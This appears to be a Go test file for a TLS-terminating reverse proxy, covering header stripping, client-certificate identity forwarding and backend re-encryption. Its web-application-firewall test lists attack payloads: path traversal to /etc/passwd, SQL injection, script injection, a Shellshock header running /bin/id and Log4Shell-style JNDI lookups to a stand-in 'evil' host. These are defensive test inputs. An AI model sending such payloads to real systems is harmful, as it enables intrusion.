package main

import (
	"bytes"
	"context"
	"crypto/sha256"
	"crypto/x509"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/Vasant18/Envelope/certs"
	"github.com/Vasant18/Envelope/tls13"
)

type proxyRig struct {
	addr    string // host:port of the proxy
	ca      *certs.CA
	inspect *safeBuffer
	log     *safeBuffer
	backend *safeBuffer // what the backend printed
}

// startProxy runs envelope's proxy in front of a plain-HTTP backend that
// reports what it receives.
func startProxy(t *testing.T, tune func(*proxyOptions, *tls13.ServerConfig)) *proxyRig {
	t.Helper()
	rig := &proxyRig{inspect: &safeBuffer{}, log: &safeBuffer{}, backend: &safeBuffer{}}
	be := httptest.NewServer(backendHandler(rig.backend))
	t.Cleanup(be.Close)
	return rig.start(t, be.URL, tune)
}

func (rig *proxyRig) start(t *testing.T, backendURL string, tune func(*proxyOptions, *tls13.ServerConfig)) *proxyRig {
	t.Helper()
	ca, err := certs.NewCA("test CA", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	id, err := ca.IssueServer([]string{"localhost"}, certs.ECDSAP256, time.Now(), time.Hour)
	if err != nil {
		t.Fatal(err)
	}
	rig.ca = ca
	key, err := tls13.NewTicketKey()
	if err != nil {
		t.Fatal(err)
	}
	cfg := &tls13.ServerConfig{Identity: id, ALPN: []string{"http/1.1"}, SessionTickets: true, TicketKeys: []tls13.TicketKey{key}}
	opts := proxyOptions{inspect: rig.inspect, log: func(f string, a ...any) { rig.log.Write([]byte(strings.TrimSpace(fmt.Sprintf(f, a...)) + "\n")) }}
	opts.backend = mustURL(t, backendURL)
	if tune != nil {
		tune(&opts, cfg)
	}
	if opts.transport == nil {
		opts.transport = backendTransport(opts.backend, tls13.ClientConfig{})
	}
	h, err := newProxyHandler(opts)
	if err != nil {
		t.Fatal(err)
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() { done <- serveTLSWith(ln, cfg, h, rig.log, 3*time.Second) }()
	t.Cleanup(func() { ln.Close(); <-done })
	_, port, _ := net.SplitHostPort(ln.Addr().String())
	rig.addr = "localhost:" + port
	return rig
}

func mustURL(t *testing.T, s string) *url.URL {
	t.Helper()
	u, err := url.Parse(s)
	if err != nil {
		t.Fatal(err)
	}
	return u
}

// fetch makes one request to the proxy with this project's own TLS client.
func (rig *proxyRig) fetch(t *testing.T, method, path string, header http.Header, body string, cfg *tls13.ClientConfig) (int, string) {
	t.Helper()
	return rig.fetchWith(t, method, path, header, body, cfg, nil)
}

func (rig *proxyRig) fetchWith(t *testing.T, method, path string, header http.Header, body string, cfg *tls13.ClientConfig, mutate func(*http.Request)) (int, string) {
	t.Helper()
	base := tls13.ClientConfig{Roots: []*x509.Certificate{rig.ca.Cert}, ALPN: []string{"http/1.1"}}
	if cfg != nil {
		base = *cfg
		base.Roots, base.ALPN = []*x509.Certificate{rig.ca.Cert}, []string{"http/1.1"}
	}
	tr := &http.Transport{DialTLSContext: ourTLSDialer(base, nil), DisableKeepAlives: true}
	defer tr.CloseIdleConnections()
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	var rd io.Reader
	if body != "" {
		rd = strings.NewReader(body)
	}
	req, err := http.NewRequestWithContext(ctx, method, "https://"+rig.addr+path, rd)
	if err != nil {
		t.Fatal(err)
	}
	for k, vs := range header {
		req.Header[k] = vs
	}
	if mutate != nil {
		mutate(req)
	}
	resp, err := (&http.Client{Transport: tr}).Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	b, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatal(err)
	}
	return resp.StatusCode, string(b)
}

func TestProxyForwardsWhatItDecryptedAndSaysWhoSentIt(t *testing.T) {
	rig := startProxy(t, nil)
	status, page := rig.fetch(t, "GET", "/hello?x=1", http.Header{
		"X-Forwarded-For":       {"6.6.6.6"},
		"X-Real-Ip":             {"6.6.6.6"},
		"Forwarded":             {"for=6.6.6.6"},
		"X-Client-Cert-Subject": {"admin"},
		"X-Envelope-Tls":        {"nothing to see"},
	}, "", nil)
	if status != 200 {
		t.Fatalf("%d\n%s", status, page)
	}
	for _, want := range []string{"GET /hello?x=1 HTTP/1.1", "X-Forwarded-For: 127.0.0.1\n", "X-Forwarded-Proto: https", "X-Forwarded-Host: " + rig.addr,
		"Host: " + rig.addr, "X-Envelope-Tls: TLSv1.3 TLS_AES_128_GCM_SHA256 X25519MLKEM768 full", "X-Envelope-Sni: localhost"} {
		if !strings.Contains(page, want) {
			t.Errorf("the backend did not receive %q:\n%s", want, page)
		}
	}
	for _, bad := range []string{"6.6.6.6", "admin", "nothing to see", "X-Client-Cert-Subject", "Forwarded: "} {
		if strings.Contains(page, bad) {
			t.Errorf("a header a client wrote reached the backend (%q):\n%s", bad, page)
		}
	}
}

func TestProxyKeepsTheBodyAndTheMethod(t *testing.T) {
	rig := startProxy(t, nil)
	status, page := rig.fetch(t, "POST", "/submit", http.Header{"Content-Type": {"application/x-www-form-urlencoded"}}, "user=bob&note=hello", nil)
	if status != 200 || !strings.Contains(page, "POST /submit HTTP/1.1") || !strings.Contains(page, `body (19 bytes): "user=bob&note=hello"`) {
		t.Errorf("%d\n%s", status, page)
	}
}

// TLS ends at the proxy: a network observer between the client and the proxy sees
// no part of the request, and the proxy, and the backend, see all of it.
func TestOnlyTheProxySideSeesThePlaintext(t *testing.T) {
	rig := startProxy(t, nil)
	wire := &recordingRelay{}
	relayAddr := wire.listen(t, rig.addr[strings.Index(rig.addr, ":")+1:])
	direct := rig.addr
	rig.addr = "localhost:" + relayAddr
	_ = direct
	secret := "password=hunter2&card=4111111111111111"
	if status, _ := rig.fetch(t, "POST", "/login", nil, secret, nil); status != 200 {
		t.Fatalf("status %d", status)
	}
	captured := wire.bytes()
	if len(captured) < 1000 {
		t.Fatalf("the relay captured only %d bytes", len(captured))
	}
	for _, leak := range []string{"hunter2", "4111", "POST", "/login", "password"} {
		if bytes.Contains(captured, []byte(leak)) {
			t.Errorf("the wire carried %q in the clear", leak)
		}
	}
	for name, where := range map[string]string{"the proxy's view": rig.inspect.String(), "the backend": rig.backend.String()} {
		if !strings.Contains(where, "hunter2") || !strings.Contains(where, "/login") {
			t.Errorf("%s did not see the request:\n%s", name, where)
		}
	}
}

// recordingRelay forwards TCP and keeps what went through, like a tap.
type recordingRelay struct {
	mu   sync.Mutex
	data []byte
}

func (r *recordingRelay) listen(t *testing.T, targetPort string) (port string) {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			go func() {
				defer c.Close()
				up, err := net.Dial("tcp", "127.0.0.1:"+targetPort)
				if err != nil {
					return
				}
				defer up.Close()
				copyAndKeep := func(dst, src net.Conn) {
					buf := make([]byte, 4096)
					for {
						n, err := src.Read(buf)
						if n > 0 {
							r.mu.Lock()
							r.data = append(r.data, buf[:n]...)
							r.mu.Unlock()
							dst.Write(buf[:n])
						}
						if err != nil {
							dst.Close()
							return
						}
					}
				}
				go copyAndKeep(up, c)
				copyAndKeep(c, up)
			}()
		}
	}()
	_, p, _ := net.SplitHostPort(ln.Addr().String())
	return p
}

func (r *recordingRelay) bytes() []byte {
	r.mu.Lock()
	defer r.mu.Unlock()
	return append([]byte(nil), r.data...)
}

func TestProxyWAFRefusesAttacksAndPassesTheRest(t *testing.T) {
	rig := startProxy(t, func(o *proxyOptions, _ *tls13.ServerConfig) { o.waf = true })
	cases := []struct {
		name, method, path, body string
		header                   http.Header
		rule                     string // empty: allowed
	}{
		{"a plain page", "GET", "/index.html?q=shoes", "", nil, ""},
		{"a form post", "POST", "/login", "user=bob&password=it's+fine", nil, ""},
		{"a path with dots in a name", "GET", "/a..b/file.v1..2", "", nil, ""},
		{"path traversal", "GET", "/files/../../etc/passwd", "", nil, "path traversal"},
		{"path traversal, encoded", "GET", "/files/%2e%2e/%2e%2e/etc/passwd", "", nil, "path traversal"},
		{"path traversal, encoded twice", "GET", "/files/%252e%252e%252fetc", "", nil, "path traversal"},
		{"SQL injection in the query", "GET", "/item?id=1%27%20OR%201%3D1", "", nil, "SQL injection"},
		{"SQL union in the query", "GET", "/item?id=1+UNION+SELECT+password+FROM+users", "", nil, "SQL injection"},
		{"SQL injection in a form body", "POST", "/login", "user=admin'+or+'1'='1&password=x", nil, "SQL injection"},
		{"script in the query", "GET", "/search?q=%3Cscript%3Ealert(1)%3C/script%3E", "", nil, "script injection"},
		{"script in a header", "GET", "/", "", http.Header{"Referer": {"javascript:alert(1)"}}, "script injection"},
		{"shell function in a header", "GET", "/cgi-bin/x", "", http.Header{"User-Agent": {"() { :;}; /bin/id"}}, "shell function injection"},
		{"a JNDI lookup in a header", "GET", "/", "", http.Header{"X-Api-Version": {"${jndi:ldap://evil/a}"}}, "JNDI lookup"},
		{"a JNDI lookup in a JSON body", "POST", "/api", `{"name":"${jndi:ldap://evil/a}"}`, nil, "JNDI lookup"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			before := rig.backend.String()
			status, page := rig.fetch(t, tc.method, tc.path, tc.header, tc.body, nil)
			reached := rig.backend.String() != before
			if tc.rule == "" {
				if status != 200 || !reached {
					t.Errorf("a clean request: %d, reached the backend %v\n%s", status, reached, page)
				}
				return
			}
			if status != 403 || !strings.Contains(page, tc.rule) || reached {
				t.Errorf("status %d, %q, reached the backend %v", status, page, reached)
			}
			if !strings.Contains(rig.log.String(), tc.rule) {
				t.Errorf("the refusal was not logged:\n%s", rig.log.String())
			}
		})
	}
}

func TestProxyRefusesABodyOverTheLimit(t *testing.T) {
	for _, waf := range []bool{true, false} {
		rig := startProxy(t, func(o *proxyOptions, _ *tls13.ServerConfig) { o.maxBody, o.waf = 100, waf })
		if status, _ := rig.fetch(t, "POST", "/small", nil, strings.Repeat("a", 100), nil); status != 200 {
			t.Errorf("waf=%v: a body at the limit: %d", waf, status)
		}
		before := rig.backend.String()
		status, _ := rig.fetch(t, "POST", "/big", nil, strings.Repeat("a", 101), nil)
		if status < 400 || strings.Contains(rig.backend.String()[len(before):], "POST /big") && waf {
			t.Errorf("waf=%v: a body over the limit gave %d", waf, status)
		}
		if waf && status != 413 {
			t.Errorf("a body over the limit gave %d, want 413", status)
		}
	}
}

func TestProxyAnswers502WhenTheBackendIsDown(t *testing.T) {
	be := httptest.NewServer(http.NotFoundHandler())
	rig := (&proxyRig{inspect: &safeBuffer{}, log: &safeBuffer{}, backend: &safeBuffer{}}).start(t, be.URL, nil)
	be.Close()
	if status, _ := rig.fetch(t, "GET", "/", nil, "", nil); status != 502 {
		t.Errorf("a dead backend gave %d", status)
	}
	if !strings.Contains(rig.log.String(), "the backend failed") {
		t.Errorf("not logged:\n%s", rig.log.String())
	}
}

func TestProxyStreamsALargeResponse(t *testing.T) {
	be := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		chunk := bytes.Repeat([]byte("0123456789abcdef"), 1024)
		for i := 0; i < 300; i++ {
			w.Write(chunk)
		}
	}))
	t.Cleanup(be.Close)
	rig := (&proxyRig{inspect: &safeBuffer{}, log: &safeBuffer{}, backend: &safeBuffer{}}).start(t, be.URL, nil)
	status, page := rig.fetch(t, "GET", "/big", nil, "", nil)
	if status != 200 || len(page) != 300*16*1024 {
		t.Errorf("%d, %d bytes", status, len(page))
	}
}

// The backend is reached over a second TLS connection, made with this project's
// own client and checked against the CA the proxy was given.
func TestProxyEncryptsAgainToAnHTTPSBackend(t *testing.T) {
	backendCA, err := certs.NewCA("backend CA", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	id, err := backendCA.IssueServer([]string{"localhost"}, certs.ECDSAP256, time.Now(), time.Hour)
	if err != nil {
		t.Fatal(err)
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	blog := &safeBuffer{}
	bdone := make(chan error, 1)
	go func() {
		bdone <- serveTLSWith(ln, &tls13.ServerConfig{Identity: id, ALPN: []string{"http/1.1"}}, backendHandler(blog), blog, 3*time.Second)
	}()
	t.Cleanup(func() { ln.Close(); <-bdone })
	_, port, _ := net.SplitHostPort(ln.Addr().String())
	backendURL := "https://localhost:" + port

	t.Run("a backend the proxy trusts", func(t *testing.T) {
		rig := (&proxyRig{inspect: &safeBuffer{}, log: &safeBuffer{}, backend: blog}).start(t, backendURL, func(o *proxyOptions, _ *tls13.ServerConfig) {
			o.transport = backendTransport(o.backend, tls13.ClientConfig{Roots: []*x509.Certificate{backendCA.Cert}, ALPN: []string{"http/1.1"}})
		})
		status, page := rig.fetch(t, "POST", "/secret", nil, "card=4111", nil)
		if status != 200 || !strings.Contains(page, `body (9 bytes): "card=4111"`) || !strings.Contains(page, "X-Forwarded-For: 127.0.0.1") {
			t.Fatalf("%d\n%s", status, page)
		}
		if !strings.Contains(blog.String(), "TLS 1.3") {
			t.Errorf("the backend did not log a TLS connection:\n%s", blog.String())
		}
	})
	t.Run("a backend whose certificate is not trusted", func(t *testing.T) {
		stranger, _ := certs.NewCA("someone else", time.Now())
		rig := (&proxyRig{inspect: &safeBuffer{}, log: &safeBuffer{}, backend: blog}).start(t, backendURL, func(o *proxyOptions, _ *tls13.ServerConfig) {
			o.transport = backendTransport(o.backend, tls13.ClientConfig{Roots: []*x509.Certificate{stranger.Cert}})
		})
		if status, _ := rig.fetch(t, "GET", "/", nil, "", nil); status != 502 {
			t.Errorf("an untrusted backend gave %d, want 502", status)
		}
	})
}

// A client certificate is checked at the handshake, and what it says is passed
// on in headers the client cannot write itself, also on a resumed connection.
func TestProxyPassesTheVerifiedClientIdentity(t *testing.T) {
	clientCA, err := certs.NewCA("client CA", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	cid, err := clientCA.IssueClient([]string{"alice"}, certs.ECDSAP256, time.Now(), time.Hour, x509.ExtKeyUsageClientAuth)
	if err != nil {
		t.Fatal(err)
	}
	rig := startProxy(t, func(_ *proxyOptions, cfg *tls13.ServerConfig) {
		cfg.ClientAuth, cfg.ClientRoots = tls13.RequestClientCert, []*x509.Certificate{clientCA.Cert}
	})
	spoof := http.Header{"X-Client-Cert-Subject": {"admin"}}
	want := sha256.Sum256(cid.Chain[0])

	_, page := rig.fetch(t, "GET", "/", spoof, "", nil)
	if strings.Contains(page, "X-Client-Cert") || strings.Contains(page, "admin") {
		t.Errorf("no client certificate, but the backend was told one:\n%s", page)
	}
	cache := tls13.NewSessionCache()
	cfg := &tls13.ClientConfig{Identity: cid, SessionCache: cache}
	for i, wantHow := range []string{"full", "resumed"} {
		// A new connection each time; the second resumes the first's session.
		_, page = rig.fetch(t, "GET", "/", spoof, "", cfg)
		if !strings.Contains(page, "X-Client-Cert-Sha256: "+hex.EncodeToString(want[:])) || !strings.Contains(page, "X-Client-Cert-Issuer: CN=client CA") ||
			!strings.Contains(page, "X-Client-Cert-Subject: CN=alice") || strings.Contains(page, "admin") || !strings.Contains(page, "X-Envelope-Tls: TLSv1.3 TLS_AES_128_GCM_SHA256 X25519MLKEM768 "+wantHow) {
			t.Errorf("connection %d (%s):\n%s", i+1, wantHow, page)
		}
	}
}

func TestProxyUsage(t *testing.T) {
	if err := runProxy(nil); err == nil {
		t.Error("no arguments were accepted")
	}
	if _, err := newProxyHandler(proxyOptions{}); err == nil {
		t.Error("a proxy with no backend was built")
	}
	if _, err := newProxyHandler(proxyOptions{backend: mustURL(t, "ftp://x")}); err == nil {
		t.Error("an ftp backend was accepted")
	}
}

// A value from a certificate or a hello cannot add a line to a header, and two
// different values never come out the same.
func TestEncodeHeaderIsSafeAndReversible(t *testing.T) {
	for in, want := range map[string]string{
		"alice":          "alice",
		"a\r\nX-Evil: 1": "a%0D%0AX-Evil: 1",
		"caf\u00e9":      "caf%C3%A9",
		"100%":           "100%25",
		"a\x00b \x7f":    "a%00b %7F",
	} {
		got := encodeHeader(in)
		if got != want {
			t.Errorf("%q -> %q, want %q", in, got, want)
		}
		if strings.ContainsAny(got, "\r\n") {
			t.Errorf("%q still has a line break", got)
		}
	}
	if encodeHeader("al\u00efce") == encodeHeader("alce") || encodeHeader("a\x00b") == encodeHeader("ab") {
		t.Error("two different names came out alike")
	}
}

// A backend that turns "_" into "-" would read X_Client_Cert_Subject as the
// proxy's header: the proxy removes those too, whatever the case.
func TestProxyRemovesSpoofedHeaderSpellings(t *testing.T) {
	rig := startProxy(t, nil)
	_, page := rig.fetch(t, "GET", "/", http.Header{
		"X_client_cert_subject": {"admin"},
		"X_envelope_tls":        {"admin"},
		"X_real_ip":             {"admin"},
		"X-Forwarded_For":       {"admin"},
		"x-client-cert-issuer":  {"admin"},
	}, "", nil)
	if strings.Contains(strings.ToLower(page), "admin") || strings.Contains(strings.ToLower(page), "client_cert") {
		t.Errorf("a spoofed header reached the backend:\n%s", page)
	}
}

// Trailers come after the body and some backends merge them into the headers: a
// client's are not forwarded, so they cannot carry an identity.
func TestProxyDoesNotForwardRequestTrailers(t *testing.T) {
	rig := startProxy(t, nil)
	status, page := rig.fetchWith(t, "POST", "/upload", nil, "payload", nil, func(r *http.Request) {
		r.ContentLength = -1 // chunked, so there is a place for trailers
		r.Trailer = http.Header{"X-Client-Cert-Subject": {"admin"}, "X-Forwarded-For": {"6.6.6.6"}}
	})
	if status != 200 || !strings.Contains(page, `body (7 bytes): "payload"`) {
		t.Fatalf("%d\n%s", status, page)
	}
	if strings.Contains(page, "admin") || strings.Contains(page, "6.6.6.6") || strings.Contains(strings.ToLower(page), "trailer") {
		t.Errorf("a trailer reached the backend:\n%s", page)
	}
}
